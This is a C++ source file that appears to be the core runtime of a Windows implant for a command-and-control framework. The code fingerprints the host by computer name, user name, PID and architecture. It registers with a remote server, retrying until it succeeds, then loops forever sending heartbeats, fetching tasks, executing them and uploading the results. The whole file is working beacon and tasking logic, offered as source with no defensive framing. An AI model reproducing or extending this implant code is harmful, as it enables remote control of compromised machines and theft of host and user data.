#include "runtime.h"

#include "protocol.h"
#include "tasks.h"
#include "transport.h"

#include <Rpc.h>
#include <windows.h>
#include <lmcons.h>

#include <chrono>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <stdexcept>
#include <string>
#include <thread>

#pragma comment(lib, "rpcrt4.lib")

namespace zant::runtime {

namespace {

struct RuntimeMetadata {
    std::string hostname;
    std::string username;
    std::string process_name;
    std::string os;
    std::string arch;
    std::uint32_t pid = 0;
};

void log_line(const std::string& message) {
    std::cerr << "[coff_runtime] " << message << '\n';
}

bool is_valid_uuid(const std::string& value) {
    RPC_CSTR uuid_str = reinterpret_cast<RPC_CSTR>(const_cast<char*>(value.c_str()));
    UUID uuid{};
    return UuidFromStringA(uuid_str, &uuid) == RPC_S_OK;
}

std::string generate_uuid() {
    UUID uuid{};
    if (UuidCreate(&uuid) != RPC_S_OK) {
        throw std::runtime_error("UuidCreate failed");
    }

    RPC_CSTR string_binding = nullptr;
    if (UuidToStringA(&uuid, &string_binding) != RPC_S_OK) {
        throw std::runtime_error("UuidToStringA failed");
    }

    const std::string value(reinterpret_cast<char*>(string_binding));
    RpcStringFreeA(&string_binding);
    return value;
}

std::string load_or_create_clientid(const std::string& path) {
    if (std::ifstream existing(path); existing) {
        std::string value;
        std::getline(existing, value);
        if (is_valid_uuid(value)) {
            return value;
        }
    }

    const auto value = generate_uuid();
    std::filesystem::path file_path(path);
    if (file_path.has_parent_path()) {
        std::filesystem::create_directories(file_path.parent_path());
    }
    std::ofstream output(path, std::ios::trunc);
    output << value;
    return value;
}

std::string basename_of_module() {
    char buffer[MAX_PATH] = {0};
    const auto len = GetModuleFileNameA(nullptr, buffer, static_cast<DWORD>(std::size(buffer)));
    if (len == 0 || len >= std::size(buffer)) {
        return "coff_runtime.exe";
    }
    return std::filesystem::path(std::string(buffer, len)).filename().string();
}

RuntimeMetadata collect_metadata() {
    RuntimeMetadata metadata{};

    char hostname[MAX_COMPUTERNAME_LENGTH + 1] = {0};
    DWORD hostname_len = MAX_COMPUTERNAME_LENGTH + 1;
    if (!GetComputerNameA(hostname, &hostname_len)) {
        throw std::runtime_error("GetComputerNameA failed");
    }

    char username[UNLEN + 1] = {0};
    DWORD username_len = UNLEN + 1;
    if (!GetUserNameA(username, &username_len)) {
        throw std::runtime_error("GetUserNameA failed");
    }

    metadata.hostname.assign(hostname, hostname_len);
    metadata.username.assign(username);
    metadata.process_name = basename_of_module();
    metadata.os = "windows";
#if defined(_M_X64)
    metadata.arch = "x64";
#elif defined(_M_IX86)
    metadata.arch = "x86";
#else
    metadata.arch = "unknown";
#endif
    metadata.pid = GetCurrentProcessId();
    return metadata;
}

RegisterPayload make_register_payload(const RuntimeMetadata& metadata) {
    RegisterPayload payload{};
    payload.implant_type = "coff_loader";
    payload.protocol_version = 1;
    payload.hostname = metadata.hostname;
    payload.username = metadata.username;
    payload.pid = metadata.pid;
    payload.process_name = metadata.process_name;
    payload.os = metadata.os;
    payload.arch = metadata.arch;
    return payload;
}

bool post_register(const TransportClient& transport, const std::string& clientid, const RuntimeMetadata& metadata) {
    transport.post_packet(build_register_packet(clientid, make_register_payload(metadata)));
    return true;
}

void post_heartbeat(const TransportClient& transport, const std::string& clientid, std::uint64_t sequence, const std::string& status) {
    HeartbeatPayload payload{};
    payload.sequence = sequence;
    payload.status = status;
    transport.post_packet(build_heartbeat_packet(clientid, payload));
}

FetchTaskResponse fetch_tasks(const TransportClient& transport, const std::string& clientid) {
    FetchTaskRequest request{};
    request.want = 1;
    const auto response = transport.post_packet(build_fetch_task_packet(clientid, request));
    return parse_fetch_task_response(response);
}

void upload_result(const TransportClient& transport, const std::string& clientid, const TaskEnvelope& task, const TaskExecutionResult& result) {
    TaskResultPayload payload{};
    payload.task_id = task.task_id;
    payload.status = result.success ? "success" : "error";
    payload.result_encoding = "utf8";
    payload.result_data = result.result_text;
    transport.post_packet(build_task_result_packet(clientid, payload));
}

}  // namespace

int run_implant(const Config& config) {
    const auto clientid = load_or_create_clientid(config.clientid_path);
    log_line("clientid: " + clientid);

    const auto metadata = collect_metadata();
    TransportClient transport(config);

    for (;;) {
        try {
            post_register(transport, clientid, metadata);
            log_line("registration succeeded");
            break;
        } catch (const std::exception& ex) {
            log_line(std::string("registration failed: ") + ex.what());
            std::this_thread::sleep_for(std::chrono::seconds(5));
        }
    }

    auto status = std::string("idle");
    std::uint64_t heartbeat_sequence = 0;
    auto last_heartbeat = std::chrono::steady_clock::now() - std::chrono::seconds(config.heartbeat_interval_seconds);
    auto last_poll = std::chrono::steady_clock::now() - std::chrono::seconds(config.poll_interval_seconds);

    for (;;) {
        const auto now = std::chrono::steady_clock::now();

        if (now - last_heartbeat >= std::chrono::seconds(config.heartbeat_interval_seconds)) {
            try {
                post_heartbeat(transport, clientid, heartbeat_sequence++, status);
            } catch (const std::exception& ex) {
                log_line(std::string("heartbeat failed: ") + ex.what());
                status = "error";
            }
            last_heartbeat = now;
        }

        if (status != "busy" && now - last_poll >= std::chrono::seconds(config.poll_interval_seconds)) {
            try {
                const auto fetched = fetch_tasks(transport, clientid);
                last_poll = now;

                for (const auto& task : fetched.tasks) {
                    log_line("received task " + task.task_id + " (" + task.task_type + ")");
                    status = "busy";
                    const auto result = execute_task(task);
                    upload_result(transport, clientid, task, result);
                    log_line("uploaded result for task " + task.task_id);
                    status = result.success ? "idle" : "error";
                }

                if (fetched.tasks.empty()) {
                    status = "idle";
                }

                if (config.run_once) {
                    return 0;
                }
            } catch (const std::exception& ex) {
                log_line(std::string("task poll failed: ") + ex.what());
                status = "error";
                if (config.run_once) {
                    return 1;
                }
            }
        }

        std::this_thread::sleep_for(std::chrono::milliseconds(200));
    }
}

}  // namespace zant::runtime
